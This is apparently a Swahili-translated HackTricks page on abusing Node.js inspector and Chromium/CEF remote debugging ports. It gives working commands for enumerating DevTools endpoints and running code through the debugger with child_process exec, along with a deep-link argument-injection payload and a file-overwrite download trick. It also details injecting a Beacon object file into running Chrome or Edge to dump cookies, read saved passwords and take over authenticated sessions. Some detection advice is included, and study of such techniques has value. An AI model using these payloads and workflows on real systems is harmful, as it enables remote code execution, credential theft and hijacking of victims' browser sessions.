# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Matumizi mabaya ya Node inspector/utatuzi wa hitilafu wa CEF

{{#include ../../banners/hacktricks-training.md}}

Mifano ya kihistoria ya vitendo ni pamoja na mwongozo wa Multimaster na shambulio la kitatuzi cha Visual Studio Code la CVE-2019-1414; itumie kama muktadha unaohusu matoleo mahususi badala ya kudhani kila lengwa la sasa la Electron au Chromium linafichua uwezo uleule.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

[Kutoka kwenye nyaraka](https://nodejs.org/learn/getting-started/debugging): Mchakato wa Node.js unapoanzishwa kwa swichi ya `--inspect`, husikiliza mteja wa utatuzi wa hitilafu. Kwa **chaguomsingi**, utasikiliza kwenye seva pangishi na mlango **`127.0.0.1:9229`**. Kila mchakato pia hupewa **UUID** **ya kipekee**.<sup>[[4]](#references)</sup>

Wateja wa inspector lazima wajue na wabainishe anwani ya seva pangishi, mlango na UUID ili kuunganisha. URL kamili itaonekana takribani hivi: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Kwa kuwa **kitatuzi cha hitilafu kina ufikiaji kamili wa mazingira ya utekelezaji ya Node.js**, mhusika hasidi anayeweza kuunganisha kwenye mlango huu anaweza kutekeleza msimbo wowote kwa niaba ya mchakato wa Node.js (**uwezekano wa kuongeza marupurupu**).<sup>[[4]](#references)</sup>

Kuna njia kadhaa za kuanzisha inspector:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Unapoanzisha mchakato unaochunguzwa, kitu kama hiki kitaonekana:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Michakato inayotegemea **CEF** (**Chromium Embedded Framework**) inaweza kufichua kitatuzi cha hitilafu kwa kutumia `--remote-debugging-port=9222`. Hii hufichua kivinjari kupitia [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) badala ya Node.js inspector, kwa hivyo mizigo ya mashambulizi inayotegemea `process` ya Node.js haitumiki moja kwa moja kwa chaguomsingi.<sup>[[2]](#references)[[5]](#references)</sup>

Unapoanzisha kivinjari kinachotatuliwa hitilafu, kitu kama hiki kitaonekana:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Kuhesabu na kudhibiti kituo cha mwisho cha CDP

Vituo vya mwisho vya ugunduzi wa HTTP hutofautisha WebSocket ya **kivinjari** na WebSocket za **malengwa** mahususi (vichupo, wafanyakazi, viendelezi, n.k.). Ulizia `/json/version` kwa kituo cha mwisho cha kivinjari na `/json/list` kwa malengwa; thamani zilizorejeshwa za `webSocketDebuggerUrl` zinaweza kudhibitiwa moja kwa moja kwa ujumbe wa aina ya JSON-RPC wa CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Kwa mfano, unganisha kwa `websocat "$BROWSER_WS"` na utume `{"id":1,"method":"Target.getTargets"}` au `{"id":2,"method":"Storage.getCookies"}`. Kwenye lengwa la ukurasa (`websocat "$PAGE_WS"`), `Runtime.evaluate` hutekelezwa kwenye renderer hiyo na `Page.captureScreenshot` hurejesha picha ya skrini iliyosimbwa kwa base64. `document.cookie` haiwezi kufichua vidakuzi vya `HttpOnly`, ilhali `Storage.getCookies` huiomba kivinjari orodha yake ya vidakuzi.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Vivinjari, WebSocket na sera ya asili moja <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Tovuti zilizofunguliwa kwenye kivinjari zinaweza kutuma maombi ya WebSocket na HTTP chini ya modeli ya usalama ya kivinjari. **Muunganisho wa awali wa HTTP** unahitajika ili **kupata kitambulisho cha kipekee cha kipindi cha utatuzi wa hitilafu**. **Sera ya asili moja** **huzuia** tovuti kuweza kuanzisha **muunganisho huu wa HTTP**. Kwa usalama wa ziada dhidi ya [**mashambulizi ya kubadilisha DNS**](https://en.wikipedia.org/wiki/DNS_rebinding), Node.js huthibitisha kwamba **vichwa vya 'Host'** vya muunganisho vinabainisha ama **anwani ya IP** au **`localhost`** kwa usahihi.<sup>[[4]](#references)</sup>

> [!TIP]
> Hizi **hatua za usalama huzuia kutumia vibaya kichunguzi** ili kuendesha msimbo kwa **kutuma tu ombi la HTTP** (jambo ambalo lingeweza kufanywa kwa kutumia vibaya udhaifu wa SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Kuanzisha kichunguzi katika michakato inayoendelea

Unaweza kutuma **ishara ya SIGUSR1** kwa mchakato wa nodejs unaoendelea ili **kuanzisha kichunguzi** kwenye lango chaguomsingi. Hata hivyo, kumbuka kwamba unahitaji kuwa na ruhusa za kutosha, kwa hivyo hii inaweza kukupa **ufikiaji wa upendeleo kwa taarifa zilizo ndani ya mchakato** lakini si kupandisha haki moja kwa moja.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Hili ni muhimu kwenye kontena kwa sababu **kusimamisha mchakato na kuanzisha mwingine** kwa `--inspect` **si chaguo** , kwa sababu **kontena** lita **komeshwa** pamoja na mchakato.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Kuunganisha kwenye kichunguzi/kisuluhishi hitilafu

Ili kuunganisha kwenye **kivinjari kinachotumia Chromium**, unaweza kufikia URL za `chrome://inspect` au `edge://inspect` kwa Chrome au Edge, mtawalia. Kwa kubofya kitufe cha Sanidi, hakikisha kwamba **mwenyeji na lango lengwa** vimeorodheshwa kwa usahihi. Picha inaonyesha mfano wa Utekelezaji wa Msimbo wa Mbali (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Baadaye, URL ya kufikia kisuluhishi hitilafu itaonekana. Kwa mfano, ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Kuunganisha kwenye kichunguzi/kisuluhishi hitilafu: Ili kuunganisha kwenye kivinjari kinachotumia Chromium ,...](<../../images/image (674).png>)

Ukitumia **mstari wa amri** , unaweza kuunganisha kwenye kisuluhishi hitilafu/kichunguzi kwa kutumia:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Zana [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug), huruhusu **kutafuta vichunguzi** vinavyoendeshwa ndani ya kifaa na **kuingiza msimbo** ndani yake.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Kumbuka kwamba **matumizi mabaya ya RCE ya NodeJS hayatafanya kazi** ikiwa umeunganisha kwenye kivinjari kupitia [**Itifaki ya Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) (unahitaji kuangalia API ili kupata mambo ya kuvutia ya kufanya nayo).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE katika Kisuluhishi Hitilafu/Kichunguzi cha NodeJS

> [!TIP]
> Ikiwa umefika hapa ukitafuta jinsi ya kupata [**RCE kupitia XSS katika Electron, tafadhali angalia ukurasa huu.**](../../desktop-application-security/electron-desktop-apps/index.html)

Baadhi ya njia za kawaida za kupata **RCE** unapoweza **kuunganisha** kwenye **kichunguzi** cha Node ni kutumia kitu kama hiki (inaonekana kwamba hili **halitafanya kazi kwenye muunganisho wa itifaki ya Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Mizigo ya Itifaki ya Chrome DevTools

Unaweza kuangalia API hapa: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
Katika sehemu hii nitaorodhesha tu mambo ya kuvutia niliyobaini kuwa watu wameyatumia kutumia vibaya itifaki hii.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Kizuizi cha wasifu chaguomsingi katika Chrome 136+

Kuanzia **Chrome 136**, Chrome hupuuza `--remote-debugging-port` na `--remote-debugging-pipe` vinapolenga **saraka chaguomsingi ya data ya Chrome**. Swichi hiyo lazima iambatane na `--user-data-dir` isiyo ya kawaida, ambayo ufunguo wake tofauti wa usimbaji fiche na hali ya kivinjari iliyotengwa huzuia mbinu rahisi inayotegemea alama za chaguo kufichua wasifu wa kawaida wa mtumiaji ulioidhinishwa. Kizuizi hiki mahususi cha Chrome hakipaswi kudhaniwa kuwa kinahusu matoleo ya zamani ya Chrome, Chrome for Testing, programu za Electron/CEF au vibadala vingine vya Chromium bila uthibitishaji.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Kwa hivyo, kuona mchakato wa sasa wa Chrome ulioanzishwa kwa `--remote-debugging-port` pekee **hakuthibitishi** kuwa CDP imewashwa. Thibitisha msikilizaji na `/json/version`, na ubaini ni wasifu upi unaotumika.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Uingizaji wa Vigezo Kupitia Viungo vya Kina

Katika [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), Rhino Security iligundua kuwa programu inayotegemea CEF **ilisajili URI maalum** katika mfumo (workspaces://index.html) iliyopokea URI nzima, kisha **ikazindua programu inayotegemea CEF** ikiwa na usanidi ulioundwa kwa sehemu kutoka kwa URI hiyo.<sup>[[8]](#references)</sup>

Iligunduliwa kuwa vigezo vya URI vilifasiriwa kutoka URL na kutumiwa kuzindua programu ya msingi ya CEF, na kumruhusu mtumiaji **kuingiza** alama **`--gpu-launcher`** kwenye **mstari wa amri** na kutekeleza mambo yoyote.<sup>[[8]](#references)</sup>

Kwa hiyo, mzigo kama huu:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Utaendesha calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Kufuta Faili kwa Kuzibadilisha

Badilisha folda ambamo **faili zilizopakuliwa zitahifadhiwa** na upakue faili ili **kubadilisha** **msimbo chanzo** unaotumiwa mara nyingi wa programu kwa **msimbo wako hasidi**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE na Utoaji wa Data kupitia WebDriver

STAR Labs ilionyesha kuwa huduma za WebDriver/CDP zilizo wazi zinaweza kuwezesha usomaji wa faili kiholela na RCE; katika baadhi ya usanidi, uelekezaji upya wa DNS unaweza kukamilisha mlolongo wa unyonyaji.<sup>[[9]](#references)</sup>

Huduma ya WebDriver ya ChromeDriver ni tofauti na Chrome DevTools/CDP. Uwezo wake wa [`goog:chromeOptions.binary`uchaguzi wa faili-tekelezi](https://developer.chrome.com/docs/chromedriver/capabilities) huchagua faili-tekelezi ya kivinjari itakayozinduliwa kwa kipindi kipya. Ikiwa mpigaji asiye na upendeleo anaweza kufikia huduma ya ChromeDriver inayoendeshwa kama root na kuwasilisha kipindi chenye njia ya faili-tekelezi inayodhibitiwa na mpigaji, uzinduzi huo unaweza kuvuka mpaka wa upendeleo wa huduma. Jibu tupu la `/sessions` halithibitishi iwapo vipindi vipya vinaweza kuundwa. Kagua mmiliki wa mchakato, ufikikaji halisi wa msikilizaji, idhini ya vipindi, ufikiaji wa faili-tekelezi na vizuizi kabla ya kuhitimisha kuwa njia hiyo inaweza kutumika; jina la mchakato au mlango unaotumika kwa kawaida pekee havitoshi. [Mwongozo wa usalama wa Google](https://developer.chrome.com/docs/chromedriver/security-considerations) unasema ChromeDriver iendeshwe chini ya akaunti isiyo na upendeleo. Uchunguzi usiotenda haupaswi kuunda kipindi cha WebDriver.

Kwa mifano zaidi ya kihistoria ya uwekaji kiotomatiki wa vivinjari na usalama wa Chromium, tazama maelezo ya Counter WebDriver na masuala ya Project Zero 773, 1742 na 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Kuwasha CDP ndani ya mchakato hai wa Chromium

Kizuizi cha Chrome kwa wasifu chaguomsingi huzuia tu njia ya kuwasha kupitia mstari wa amri. Kwa ufikiaji wa kutosha wa kiwango cha mtumiaji huyo huyo ili kudhibiti mchakato wa kivinjari, [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) ya awali na [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) ya Cobalt Strike huita kipengele cha Chromium kisichosafirishwa nje `content::DevToolsAgentHost::StartRemoteDebuggingServer` ndani ya `chrome.exe` au `msedge.exe` ambayo tayari inaendeshwa. Kwa hiyo endpoint ni ya wasifu halisi, ikihifadhi vichupo, viendelezi, vidakuzi na hali ya uthibitishaji.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Kwa michakato ya kawaida ya x64 Chrome/Edge, BOF hutafuta dirisha la kivinjari na `chrome.dll`/`msedge.dll` iliyopakiwa, huchanganua PE ya mbali kutafuta sahihi zilizofunikwa, hutenga stabi na kizuizi cha muktadha, hubadilisha kwa muda utaratibu wa dirisha, na kutekeleza mwito wa mwisho kwenye **uzi wa UI** wa kivinjari. Ingizo za muda wa utekelezaji zinazohusika ni `StartRemoteDebuggingServer`, `operator new` ya Chromium, `TCPServerSocketFactory::CreateForHttpServer`, na vtable ya factory. Utekelezaji husitishwa isipokuwa kila sahihi ya lazima ipatikane mara moja tu.<sup>[[15]](#references)[[16]](#references)</sup>

BOF hupokea hali ya kivinjari na porti ya hiari. Kisha hati yake saidizi inaweza kuthibitisha endpoint na kukusanya vidakuzi; `chrome-iso` ni njia tofauti kwa mpaka wa Windows Process Isolation wa Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Njia ya `chrome-iso` hutumia vishikio vilivyo na ruhusa za kuuliza pekee kwa mchakato uliotengwa. Hutambua `chrome.dll` iliyosakinishwa ambayo ukubwa wa picha yake ya PE unalingana na ule wa mchakato unaoendeshwa, hutatua alama kutoka kwenye picha hiyo ya ndani, na hutumia usambazaji wa `WindowImpl` wa Chromium pamoja na `WM_COPYDATA` ya kusawazisha na ndoano ya User32 ya picha iliyopo ili kufikia uzi wa UI.<sup>[[16]](#references)</sup>

> [!WARNING]
> Hii ni mbinu ya **udanganyifu wa mchakato wa kivinjari baada ya mfumo kuathiriwa** , si njia ya kupita uthibitishaji wa mtandao. Hutegemea build kwa sababu alama husika za C++ hazijasafirishwa na zinaweza kubadilika baada ya masasisho ya kivinjari.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Kusasisha sahihi baada ya masasisho ya kivinjari

Tumia toleo halisi la `chrome.dll` au `msedge.dll` lililosakinishwa kwenye lengwa na PDB yake inayolingana. `symchk.exe` kutoka Windows SDK hupakua alama; kisha hati za hazina hutafuta `StartRemoteDebuggingServer`, hutambua ingizo za allocator/socket-factory, au kuthibitisha kila sahihi iliyopachikwa kwenye BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Matokeo ya kutopatikana au kupatikana mara nyingi hayapaswi kubadilishwa na anwani ya kubahatisha. Ikiwa muundo unaojulikana wa `operator new` au `CreateForHttpServer` umebadilika sana kiasi cha kushindwa kuanzisha mask mpya, tumia `pe_signature_finder.py` pamoja na PDB kukagua alama hiyo na kupata mfuatano wa baiti wa kipekee katika moduli lengwa.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Uchotaji wa kivinjari kilichothibitishwa kwa kutumia CDP Toolkit

Mbinu hii haisimbui ABE (App-Bound Encryption) ikiwa nje ya mtandao wala kuondoa uunganishaji na kifaa. Badala yake, huchukulia kivinjari halali kama **oracle ya usimbuaji na proksi ya mwingiliano iliyothibitishwa**: `Storage.getCookies` huiomba kivinjari kinachoendesha orodha ya vidakuzi vyake, huku mtiririko wa kazi wa urambazaji/picha ya skrini ukihifadhi maombi, hifadhi, uthibitishaji wa biashara na tabia inayofungamana na kifaa ndani ya kivinjari kilichopo cha mwathiriwa.<sup>[[17]](#references)[[18]](#references)</sup>

Baada ya kuelekeza kisikilizaji cha CDP cha loopback kupitia njia ya mpitishaji ya mwendeshaji, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) inaweza kuorodhesha na kukusanya vielelezo vya kawaida.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump`, na `tabs screenshot` kwa kiasi kikubwa ni vifuniko vya `/json/version`, orodha lengwa, `Storage.getCookies`, na `Page.captureScreenshot`. Historia, alamisho, viendelezi na metadata ya nywila badala yake huhitaji lengwa la muda la WebUI la `chrome://`/`edge://`: toolkit husubiri uso uonekane, hukagua modeli au DOM yake, hukusanya matokeo, na kufunga lengwa.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` huenda mbali zaidi: hufungua asili halisi ya kuingia iliyohifadhiwa, huweka fokasi kwenye sehemu ya kitambulisho, huchagua pendekezo asilia la kujaza kiotomatiki kwa kutumia matukio ya ingizo ya CDP, na kusoma thamani zilizojazwa. Asili/porti/njia lazima ilingane kwa karibu na eneo la nenosiri lililohifadhiwa; hali inayoonekana ndiyo chaguo-msingi la kuaminika kwa sababu kidirisha ibukizi cha mapendekezo ni kiolesura asilia cha kivinjari.<sup>[[17]](#references)[[18]](#references)</sup>

Kwa mwingiliano wa moja kwa moja, `browser-takeover screencast` hutiririsha fremu na kutuma ingizo kwa lengwa halisi (ikiwemo hali za usuli au nje ya skrini). `browser-takeover proxy` badala yake hupokea `CONNECT` za HTTP na HTTPS kwenye kifaa cha ndani na kutuma maombi ya juu kupitia lengwa fiche za Chrome, ikirejea kwenye vichupo vya usuli pale lengwa fiche zisipopatikana; hii huhifadhi muktadha wa mtandao/uthibitishaji wa mwathiriwa lakini si mwaminifu sana kwa programu changamano za upande wa mteja, kwa sababu kivinjari cha mwendeshaji ndicho huchora maudhui yaliyorejeshwa.<sup>[[17]](#references)[[18]](#references)</sup>

Kwa utambuzi, usitegemee tu telemetria ya mstari wa amri ya `--remote-debugging-*`: pia linganisha vishikio visivyo vya kawaida na shughuli za kumbukumbu dhidi ya michakato ya kivinjari (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, uundaji wa nyuzi), uingizaji wa DLL, na soketi zisizotarajiwa za kusikiliza za loopback zinazomilikiwa na Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Baada ya Unyonyaji

Katika mazingira halisi na **baada ya kuathiri** Kompyuta ya mtumiaji inayotumia kivinjari kinachotegemea Chromium, mbinu ya zamani ilikuwa kuwasha upya kivinjari huku utatuzi ukiwa umewashwa na kuelekeza mlango wa loopback. Hii inaweza kufichua hali ya kuvinjari ya mwathiriwa kwenye bidhaa/matoleo ambayo bado yanakubali wasifu uliochaguliwa, lakini Chrome 136+ haitakubali njia hii dhidi ya saraka yake chaguomsingi ya data.<sup>[[7]](#references)[[14]](#references)</sup>

Amri ya awali ya kuwasha upya imehifadhiwa hapa chini kwa malengo ya matoleo ya zamani/maalum. Amri ya pili ndiyo njia inayotumika kwa Chrome ya sasa, lakini huunda wasifu uliojitenga badala ya kufungua upya hali ya kawaida ya mwathiriwa iliyo na uthibitishaji.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Kwa mbinu za Chromium za macOS zinazohusu kuwasha upya, viendelezi na CDP, tazama [Uingizaji wa Chromium kwenye macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - Zana ya ukaguzi na unyonyaji wa kitatuzi cha CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Utekelezaji wa Msimbo wa Mbali katika Visual Studio Code kupitia Kitatuzi cha Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Mwongozo wa Utatuzi wa Node.js - Kuanza](https://nodejs.org/learn/getting-started/debugging)
- [5] [Itifaki ya Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Maandishi ya Suluhisho la corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Baada ya Unyonyaji: Kutumia Vibaya Kipengele cha Utatuzi cha Chrome Kuchunguza na Kudhibiti Vipindi vya Kuvinjari kwa Mbali](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: Utekelezaji wa Msimbo wa Mbali katika AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Unazungumza Nami? - Utekelezaji wa Msimbo wa Mbali wa WebDriver kupitia DNS Rebinding na CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - Kutoka Bot hadi Utekelezaji wa Msimbo wa Mbali](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero, Suala la 773 (kifuatiliaji hitilafu cha Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero, Suala la 1742 (kifuatiliaji hitilafu cha Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero, Suala la 1944 (kifuatiliaji hitilafu cha Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Mabadiliko ya swichi za utatuzi wa mbali ili kuboresha usalama - Chrome kwa Wasanidi Programu](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Kuingiza CDP kwenye kivinjari cha Edge kinachoendesha: Uchunguzi wa kina wa uwekaji wa zana za wakati wa utekelezaji kwenye kivinjari](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Kurudi kwa Jitu la Vidakuzi](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
